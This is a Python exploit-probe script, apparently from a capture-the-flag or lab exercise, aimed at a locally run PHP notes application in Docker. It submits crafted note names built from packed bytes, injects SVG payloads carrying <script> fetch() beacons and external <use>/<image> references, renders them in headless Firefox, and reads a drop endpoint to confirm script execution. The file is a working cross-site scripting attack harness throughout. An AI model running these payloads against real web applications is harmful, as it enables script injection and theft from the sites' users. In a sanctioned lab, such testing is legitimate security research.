#!/usr/bin/env python3
from __future__ import annotations

import html
import json
import os
import re
import shlex
import struct
import subprocess
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path


ROOT = Path(__file__).resolve().parent
BASE = f"http://127.0.0.1:{os.environ.get('APP_PORT', '28080')}"
CONTAINER = "xdd-codex08-local"


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


OPENER = urllib.request.build_opener(NoRedirect)


def run(cmd: list[str], **kwargs) -> subprocess.CompletedProcess[str]:
    env = dict(os.environ)
    env.setdefault("DOCKER_HOST", f"unix://{Path.home()}/.colima/default/docker.sock")
    return subprocess.run(cmd, text=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, env=env, **kwargs)


def docker_exec(script: str, timeout: int = 30) -> subprocess.CompletedProcess[str]:
    return run(["docker", "exec", CONTAINER, "bash", "-lc", script], timeout=timeout)


def ensure_stack() -> None:
    ps = run(["docker", "ps", "--filter", f"name=^{CONTAINER}$", "--format", "{{.Names}}"], timeout=10)
    if CONTAINER in ps.stdout.splitlines():
        return
    env = dict(os.environ)
    env["APP_PORT"] = os.environ.get("APP_PORT", "28080")
    env["REVIEW_PORT"] = os.environ.get("REVIEW_PORT", "28081")
    env.setdefault("DOCKER_HOST", f"unix://{Path.home()}/.colima/default/docker.sock")
    p = subprocess.run(["bash", str(ROOT / "02_build_run_local_stack.sh")], cwd=ROOT, text=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, env=env, timeout=180)
    if p.returncode != 0:
        raise RuntimeError(f"stack failed\n{p.stdout[-4000:]}\n{p.stderr[-4000:]}")


def req(path: str, data: bytes | None = None, headers: dict[str, str] | None = None):
    request = urllib.request.Request(BASE + path, data=data, headers=headers or {})
    try:
        with OPENER.open(request, timeout=10) as res:
            return res.status, dict(res.headers), res.read(1_000_000)
    except urllib.error.HTTPError as exc:
        return exc.code, dict(exc.headers), exc.read(1_000_000)


def raw_name(target: int = 0x1800) -> bytes:
    return b"''''" + struct.pack("<H", target)


def form(fields: dict[str, bytes | str]) -> bytes:
    out: list[bytes] = []
    for key, value in fields.items():
        raw = value if isinstance(value, bytes) else value.encode()
        out.append(key.encode() + b"=" + urllib.parse.quote_from_bytes(raw).encode())
    return b"&".join(out)


def create_raw_note(markup: str, slot: str) -> str:
    status, headers, body = req(
        "/draft.php",
        form({"name": raw_name(), "memo": b"", "slot": slot}),
        {"Content-Type": "application/x-www-form-urlencoded"},
    )
    loc = headers.get("Location", "")
    if status != 303 or "id=" not in loc:
        raise RuntimeError(f"draft failed {slot}: {status} {loc!r} {body[:200]!r}")
    return loc + "&" + urllib.parse.urlencode({"carry": markup})


def clear_drop(slot: str) -> None:
    script = "php -r 'require \"/var/www/html/src/common.php\"; @unlink(drop_path(" + json.dumps(slot) + "));'"
    docker_exec(script)


def read_drop(slot: str) -> str:
    status, _headers, body = req("/drop.php?" + urllib.parse.urlencode({"slot": slot}))
    text = body.decode("utf-8", "replace")
    m = re.search(r"<pre>(.*?)</pre>", text, re.S)
    return html.unescape(m.group(1)) if status == 200 and m else text[:300]


def run_firefox(path: str, timeout: int = 10) -> dict:
    url = "http://127.0.0.1:8080" + path
    script = f"""
set -euo pipefail
profile="$(mktemp -d /tmp/codex31-svg.XXXXXX)"
timeout {timeout}s firefox-esr --headless --new-instance --no-remote --profile "$profile" \
  --screenshot /tmp/codex31_svg.png {shlex.quote(url)} \
  >/tmp/codex31_svg.out 2>/tmp/codex31_svg.err || true
sleep 1
cat /tmp/codex31_svg.out /tmp/codex31_svg.err || true
rm -rf "$profile"
"""
    p = docker_exec(script, timeout=timeout + 8)
    return {"returncode": p.returncode, "stdout_tail": p.stdout[-1000:], "stderr_tail": p.stderr[-1000:]}


def docker_logs() -> str:
    p = run(["docker", "logs", "--tail", "500", CONTAINER], timeout=20)
    return p.stdout + p.stderr


def main() -> int:
    ensure_stack()
    marker = "codex31" + str(int(time.time()))

    source_run_slot = marker + "-source-script"
    image_hit_slot = marker + "-source-image"
    inline_run_slot = marker + "-inline-script"
    for slot in [source_run_slot, image_hit_slot, inline_run_slot]:
        clear_drop(slot)

    source_js = f"fetch('/drop.php?slot={source_run_slot}',{{method:'POST',body:'external-svg-script'}})"
    inline_js = f"fetch('/drop.php?slot={inline_run_slot}',{{method:'POST',body:'inline-svg-script'}})"
    source_svg = (
        '<svg xmlns="http://www.w3.org/2000/svg" width="16" height="16">'
        '<g id="codex31shape"><rect width="16" height="16" fill="red"/>'
        f'<image href="/drop.php?slot={image_hit_slot}" width="1" height="1"/>'
        f"<script>{source_js}</script>"
        "</g></svg>"
    )
    source = create_raw_note(source_svg, marker + "-source")

    cases = [
        ("inline-svg-script", f'<svg xmlns="http://www.w3.org/2000/svg"><script>{inline_js}</script></svg>'),
        ("external-use-view", f'<svg xmlns="http://www.w3.org/2000/svg"><use href="{source}#codex31shape"></use></svg>'),
        ("external-svg-image-view", f'<svg xmlns="http://www.w3.org/2000/svg"><image href="{source}" width="10" height="10"></image></svg>'),
        ("html-img-view", f'<img src="{source}" alt="x">'),
    ]
    results = []
    for label, markup in cases:
        loc = create_raw_note(markup, marker + "-" + label)
        before = {slot: read_drop(slot) for slot in [source_run_slot, image_hit_slot, inline_run_slot]}
        ff = run_firefox(loc)
        after = {slot: read_drop(slot) for slot in [source_run_slot, image_hit_slot, inline_run_slot]}
        results.append({"label": label, "location": loc, "before": before, "after": after, "firefox": ff})

    logs = docker_logs()
    log_markers = sorted(set(re.findall(rf"{re.escape(marker)}-[A-Za-z0-9_-]+", logs)))
    hits = {row["label"]: {k: v for k, v in row["after"].items() if v} for row in results}
    report = {
        "base": BASE,
        "marker": marker,
        "source": source,
        "results": results,
        "hits": hits,
        "log_markers": log_markers,
        "source_requested": (urllib.parse.urlparse(source).query.split("&")[0] in logs) or (source in logs),
    }
    (ROOT / "31_external_svg_resource_probe.json").write_text(json.dumps(report, indent=2, sort_keys=True))
    lines = [
        "# external svg resource probe",
        f"base={BASE}",
        f"marker={marker}",
        f"source={source}",
        "hits=" + json.dumps(hits, sort_keys=True),
        "log_markers=" + json.dumps(log_markers),
    ]
    (ROOT / "31_external_svg_resource_probe.out").write_text("\n".join(lines) + "\n")
    print("\n".join(lines))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
